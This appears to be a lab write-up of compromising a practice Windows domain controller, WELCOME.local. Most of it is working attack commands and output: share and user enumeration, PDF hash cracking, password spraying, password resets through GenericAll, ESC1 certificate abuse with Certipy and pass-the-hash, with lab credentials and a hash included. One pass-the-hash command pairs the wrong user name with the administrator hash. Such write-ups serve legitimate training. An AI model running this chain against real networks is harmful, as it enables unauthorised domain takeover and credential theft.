# Welcome (AD) easy HSM

```bash
nmap -sC -sV -A 10.1.162.36 -T4
```

```
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-16 04:37 -0500
Nmap scan report for 10.1.162.36
Host is up (0.28s latency).
Not shown: 987 filtered tcp ports (no-response)
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-16 09:38:05Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: WELCOME.local, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.WELCOME.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.WELCOME.local
| Not valid before: 2026-12-07T19:06:24
|_Not valid after:  2027-12-07T19:06:24
|_ssl-date: 2026-12-16T09:39:20+00:00; -1s from scanner time.
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: WELCOME.local, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-16T09:39:20+00:00; -1s from scanner time.
| ssl-cert: Subject: commonName=DC01.WELCOME.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.WELCOME.local
| Not valid before: 2026-12-07T19:06:24
|_Not valid after:  2027-12-07T19:06:24
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: WELCOME.local, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.WELCOME.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.WELCOME.local
| Not valid before: 2026-12-07T19:06:24
|_Not valid after:  2027-12-07T19:06:24
|_ssl-date: 2026-12-16T09:39:20+00:00; -1s from scanner time.
3269/tcp open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: WELCOME.local, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.WELCOME.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.WELCOME.local
| Not valid before: 2026-12-07T19:06:24
|_Not valid after:  2027-12-07T19:06:24
|_ssl-date: 2026-12-16T09:39:20+00:00; -1s from scanner time.
3389/tcp open  ms-wbt-server Microsoft Terminal Services
|_ssl-date: 2026-12-16T09:39:20+00:00; -1s from scanner time.
| ssl-cert: Subject: commonName=DC01.WELCOME.local
| Not valid before: 2026-12-06T19:15:23
|_Not valid after:  2027-06-07T19:15:23
| rdp-ntlm-info:
|   Target_Name: WELCOME
|   NetBIOS_Domain_Name: WELCOME
|   NetBIOS_Computer_Name: DC01
|   DNS_Domain_Name: WELCOME.local
|   DNS_Computer_Name: DC01.WELCOME.local
|   Product_Version: 10.0.20348
|_  System_Time: 2026-12-16T09:39:01+00:00
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
No OS matches for host
Network Distance: 3 hops
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: mean: -1s, deviation: 0s, median: -1s
| smb2-time:
|   date: 2026-12-16T09:39:02
|_  start_date: N/A
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled and required

TRACEROUTE (using port 445/tcp)
HOP RTT       ADDRESS
1   278.66 ms 10.200.0.1
2   ...
3   280.55 ms 10.1.162.36

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 101.12 seconds
```

The target is a Windows Server domain controller:

* **Hostname:** `DC01`
* **Domain:** `WELCOME.local`
* **Domain controller:** `DC01.WELCOME.local`
* **Operating system:** Windows Server 2022 Build 20348
* **SMB signing:** Enabled and required

{% stepper %}
{% step %}
### Generate the hosts file

Generate host entries for the target IP.

```bash
nxc smb 10.1.162.36 -u 'e.hills' -p 'Il0vemyj0b2025!' --generate-hosts-file hosts.txt
```
{% endstep %}

{% step %}
### Enumerate SMB shares

Check the share permissions available to the `e.hills` account.

```bash
nxc smb WELCOME.local -u 'e.hills' -p 'Il0vemyj0b2025!' --shares
```

!\[\[Pasted image 20261216160448.png]]
{% endstep %}

{% step %}
### Enumerate Active Directory users

Enumerate domain users with the `e.hills` account.

```bash
nxc ldap WELCOME.local -u 'e.hills' -p 'Il0vemyj0b2025!' --users
```

!\[\[Pasted image 20261216162451.png]]

Export the users to a text file.

```bash
nxc ldap WELCOME.local -u 'e.hills' -p 'Il0vemyj0b2025!' --users-export output.txt
```

!\[\[Pasted image 20261216223615.png]]
{% endstep %}

{% step %}
### Access the Human Resources share

The `e.hills` account has read permissions on the Human Resources share.

```bash
smbclient //10.1.162.36/"Human Resources" -U e.hills%'Il0vemyj0b2025!'
```

!\[\[Pasted image 20261216230714.png]]

There are PDF files in the HR share. Download all available files for review.

!\[\[Pasted image 20261217162331.png]]

Use `mget *` to download all files.

!\[\[Pasted image 20261216231455.png]]

Downloaded files:

!\[\[Pasted image 20261216232902.png]]
{% endstep %}

{% step %}
### Crack the protected PDF

There are five files in the HR folder, but only four are accessible. The fifth file is password protected, and the other PDFs do not contain useful information.

!\[\[Pasted image 20261216232819.png]]

Crack the PDF hash with John.

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt pdf.hash
```

The password is recovered by cracking the hash with John.

!\[\[Pasted image 20261216233149.png]]
{% endstep %}

{% step %}
### Password spray the discovered default password

The protected PDF contains a default password for users. Password spraying against the enumerated users identifies valid credentials for `a.harris`.

Check the SMB shares available to `a.harris`.

```bash
nxc smb WELCOME.local -u 'a.harris' -p 'Welcome2025!@' --shares
```

!\[\[Pasted image 20261216234043.png]]
{% endstep %}

{% step %}
### Obtain access as A.HARRIS

Access the host with Evil-WinRM as `a.harris`.

!\[\[Pasted image 20261216234733.png]]

Retrieve `user.txt`.

!\[\[Pasted image 20261216235207.png]]

The user flag is obtained.
{% endstep %}

{% step %}
### Enumerate A.HARRIS privileges

List the privileges assigned to `a.harris`.

```bash
whoami /priv
```

!\[\[Pasted image 20261216235557.png]]
{% endstep %}

{% step %}
### Collect BloodHound data

Collect BloodHound data from the target using `bloodhound-python`.

```bash
bloodhound-python -d WELCOME.local -u 'e.hills' -p 'Il0vemyj0b2025!' -ns 10.1.162.36 -c All --zip
```

!\[\[Pasted image 20261216164055.png]]

Domain Admins in BloodHound:

!\[\[Pasted image 20261216164826.png]]

The current user does not show any outbound object controls.

!\[\[Pasted image 20261216193206.png]]
{% endstep %}

{% step %}
### Take over I.PARK through GenericAll

Since `A.HARRIS` has full access to `I.PARK` through GenericAll, change the password using BloodyAD.

!\[\[Pasted image 20261216235902.png]]

```bash
bloodyad -u 'a.harris' -p 'Welcome2025!@' -d WELCOME.local -i 10.1.162.36 set password 'I.PARK@WELCOME.LOCAL' 'pwned123!'
```

```
[+] Password changed successfully!
```

!\[\[Pasted image 20261217001225.png]]

Check the shares accessible to `I.PARK`.

!\[\[Pasted image 20261217002118.png]]

Review the outbound object controls for `I.PARK`.

!\[\[Pasted image 20261217002405.png]]
{% endstep %}

{% step %}
### Take over SVC\_CA

Change the password for `SVC_CA` using the `I.PARK` account and BloodyAD.

```bash
bloodyad -u 'I.PARK' -p 'pwned123!' -d WELCOME.local -i 10.1.162.36 set password 'SVC_CA@WELCOME.LOCAL' 'pwned123!'
```

!\[\[Pasted image 20261217002631.png]]

Check the permissions available to `SVC_CA`.

```bash
nxc smb WELCOME.local -u 'SVC_CA' -p 'pwned123!' --shares
```

!\[\[Pasted image 20261217002930.png]]

Check for RDP access using NetExec.

!\[\[Pasted image 20261217003747.png]]
{% endstep %}

{% step %}
### Enumerate AD CS

Check for Active Directory Certificate Services with the `SVC_CA` account.

```bash
xypher@kali:~/Desktop/hacksmarter/welcome/lab$ nxc ldap "WELCOME.local" -u 'SVC_CA' -p 'pwned123!' -M certipy-find
```

```
xypher@kali:~/Desktop/hacksmarter/welcome/lab$ nxc ldap "WELCOME.local" -u 'SVC_CA' -p 'pwned123!' -M certipy-find
LDAP          10.1.162.36     389    DC01             [*] Windows Server 2022 Build 20348 (name:DC01) (domain:WELCOME.local) (signing:None) (channel binding:Never)
LDAP          10.1.162.36     389    DC01             [+] WELCOME.local\SVC_CA:pwned123!
CERTIPY-...   10.1.162.36     389    DC01             Certificate Authorities
CERTIPY-...   10.1.162.36     389    DC01               0
CERTIPY-...   10.1.162.36     389    DC01                 CA Name                             : WELCOME-CA
CERTIPY-...   10.1.162.36     389    DC01                 DNS Name                            : DC01.WELCOME.local
CERTIPY-...   10.1.162.36     389    DC01                 Certificate Subject                 : CN=WELCOME-CA, DC=WELCOME, DC=local
CERTIPY-...   10.1.162.36     389    DC01                 Certificate Serial Number           : 6E7A025A45F4E6A14E1F08B77737AFD9
CERTIPY-...   10.1.162.36     389    DC01                 Certificate Validity Start          : 2025-09-13 16:39:33+00:00
CERTIPY-...   10.1.162.36     389    DC01                 Certificate Validity End            : 2030-09-13 16:49:33+00:00
CERTIPY-...   10.1.162.36     389    DC01                 Web Enrollment
CERTIPY-...   10.1.162.36     389    DC01                   HTTP
CERTIPY-...   10.1.162.36     389    DC01                     Enabled                         : False
CERTIPY-...   10.1.162.36     389    DC01                   HTTPS
CERTIPY-...   10.1.162.36     389    DC01                     Enabled                         : False
CERTIPY-...   10.1.162.36     389    DC01                 User Specified SAN                  : Disabled
CERTIPY-...   10.1.162.36     389    DC01                 Request Disposition                 : Issue
CERTIPY-...   10.1.162.36     389    DC01                 Enforce Encryption for Requests     : Enabled
CERTIPY-...   10.1.162.36     389    DC01                 Active Policy                       : CertificateAuthority_MicrosoftDefault.Policy
CERTIPY-...   10.1.162.36     389    DC01                 Permissions
CERTIPY-...   10.1.162.36     389    DC01                   Owner                             : WELCOME.LOCAL\Administrators
CERTIPY-...   10.1.162.36     389    DC01                   Access Rights
CERTIPY-...   10.1.162.36     389    DC01                     ManageCa                        : WELCOME.LOCAL\Administrators
CERTIPY-...   10.1.162.36     389    DC01                                                       WELCOME.LOCAL\Domain Admins
CERTIPY-...   10.1.162.36     389    DC01                                                       WELCOME.LOCAL\Enterprise Admins
CERTIPY-...   10.1.162.36     389    DC01                     ManageCertificates              : WELCOME.LOCAL\Administrators
CERTIPY-...   10.1.162.36     389    DC01                                                       WELCOME.LOCAL\Domain Admins
CERTIPY-...   10.1.162.36     389    DC01                                                       WELCOME.LOCAL\Enterprise Admins
CERTIPY-...   10.1.162.36     389    DC01                     Enroll                          : WELCOME.LOCAL\Authenticated Users
CERTIPY-...   10.1.162.36     389    DC01             Certificate Templates
CERTIPY-...   10.1.162.36     389    DC01               0
CERTIPY-...   10.1.162.36     389    DC01                 Template Name                       : Welcome-Template
CERTIPY-...   10.1.162.36     389    DC01                 Display Name                        : Welcome-Template
CERTIPY-...   10.1.162.36     389    DC01                 Certificate Authorities             : WELCOME-CA
CERTIPY-...   10.1.162.36     389    DC01                 Enabled                             : True
CERTIPY-...   10.1.162.36     389    DC01                 Client Authentication               : True
CERTIPY-...   10.1.162.36     389    DC01                 Enrollment Agent                    : False
CERTIPY-...   10.1.162.36     389    DC01                 Any Purpose                         : False
CERTIPY-...   10.1.162.36     389    DC01                 Enrollee Supplies Subject           : True
CERTIPY-...   10.1.162.36     389    DC01                 Certificate Name Flag               : EnrolleeSuppliesSubject
CERTIPY-...   10.1.162.36     389    DC01                 Enrollment Flag                     : PublishToDs
CERTIPY-...   10.1.162.36     389    DC01                 Extended Key Usage                  : Server Authentication
CERTIPY-...   10.1.162.36     389    DC01                                                       Client Authentication
CERTIPY-...   10.1.162.36     389    DC01                 Requires Manager Approval           : False
CERTIPY-...   10.1.162.36     389    DC01                 Requires Key Archival               : False
CERTIPY-...   10.1.162.36     389    DC01                 Authorized Signatures Required      : 0
CERTIPY-...   10.1.162.36     389    DC01                 Schema Version                      : 2
CERTIPY-...   10.1.162.36     389    DC01                 Validity Period                     : 1 year
CERTIPY-...   10.1.162.36     389    DC01                 Renewal Period                      : 6 weeks
CERTIPY-...   10.1.162.36     389    DC01                 Minimum RSA Key Length              : 2048
CERTIPY-...   10.1.162.36     389    DC01                 Template Created                    : 2025-09-14T03:12:52+00:00
CERTIPY-...   10.1.162.36     389    DC01                 Template Last Modified              : 2025-10-30T02:19:35+00:00
CERTIPY-...   10.1.162.36     389    DC01                 Permissions
CERTIPY-...   10.1.162.36     389    DC01                   Enrollment Permissions
CERTIPY-...   10.1.162.36     389    DC01                     Enrollment Rights               : WELCOME.LOCAL\svc ca
CERTIPY-...   10.1.162.36     389    DC01                                                       WELCOME.LOCAL\Domain Admins
CERTIPY-...   10.1.162.36     389    DC01                                                       WELCOME.LOCAL\Enterprise Admins
CERTIPY-...   10.1.162.36     389    DC01                   Object Control Permissions
CERTIPY-...   10.1.162.36     389    DC01                     Owner                           : WELCOME.LOCAL\Administrator
CERTIPY-...   10.1.162.36     389    DC01                     Full Control Principals         : WELCOME.LOCAL\Domain Admins
CERTIPY-...   10.1.162.36     389    DC01                                                       WELCOME.LOCAL\Enterprise Admins
CERTIPY-...   10.1.162.36     389    DC01                     Write Owner Principals          : WELCOME.LOCAL\Domain Admins
CERTIPY-...   10.1.162.36     389    DC01                                                       WELCOME.LOCAL\Enterprise Admins
CERTIPY-...   10.1.162.36     389    DC01                     Write Dacl Principals           : WELCOME.LOCAL\Domain Admins
CERTIPY-...   10.1.162.36     389    DC01                                                       WELCOME.LOCAL\Enterprise Admins
CERTIPY-...   10.1.162.36     389    DC01                     Write Property Enroll           : WELCOME.LOCAL\Domain Admins
CERTIPY-...   10.1.162.36     389    DC01                                                       WELCOME.LOCAL\Enterprise Admins
CERTIPY-...   10.1.162.36     389    DC01                 [+] User Enrollable Principals      : WELCOME.LOCAL\svc ca
CERTIPY-...   10.1.162.36     389    DC01                 [!] Vulnerabilities
CERTIPY-...   10.1.162.36     389    DC01                   ESC1                              : Enrollee supplies subject and template allows client authentication.
CERTIPY-...   10.1.162.36     389    DC01                   ESC17                             : Enrollee supplies subject and template allows server authentication.
CERTIPY-...   10.1.162.36     389    DC01                 [*] Remarks
CERTIPY-...   10.1.162.36     389    DC01                   ESC17                             : Other prerequisites may be required for this to be exploitable. See the wiki for more details
```

The `Welcome-Template` certificate template is vulnerable to ESC1 because the enrollee can supply the subject and the template supports client authentication.
{% endstep %}

{% step %}
### Exploit ESC1

Request a certificate for the Administrator account.

```bash
certipy-ad req -u 'SVC_CA@WELCOME.LOCAL' -p 'pwned123!' -dc-ip 10.1.162.36 -target 10.1.162.36 -ca 'WELCOME-CA' -template 'Welcome-Template' -upn 'administrator@welcome.local' -sid 'S-1-5-21-141921413-1529318470-1830575104-1112'
```

!\[\[Pasted image 20261217011312.png]]

Authenticate using the generated certificate.

```bash
certipy-ad auth -pfx administrator.pfx -dc-ip 10.1.162.36
```

!\[\[Pasted image 20261217011628.png]]
{% endstep %}

{% step %}
### Pass the NTLM hash

The first hash is the LM hash. Use the second hash, the NTLM hash, for authentication.

```bash
evil-winrm -u 'SVC_CA' -H '0cf1b799460a39c852068b7c0574677a' -i WELCOME.local
```

NetExec can also be used.

```bash
nxc winrm dc01.welcome.local -u administrator -H put-your-hash-here
```

!\[\[Pasted image 20261217012412.png]]
{% endstep %}
{% endstepper %}

### Fully Compromised the admin

!\[\[Pasted image 20261217163641.png]]

### Compromised the full domain
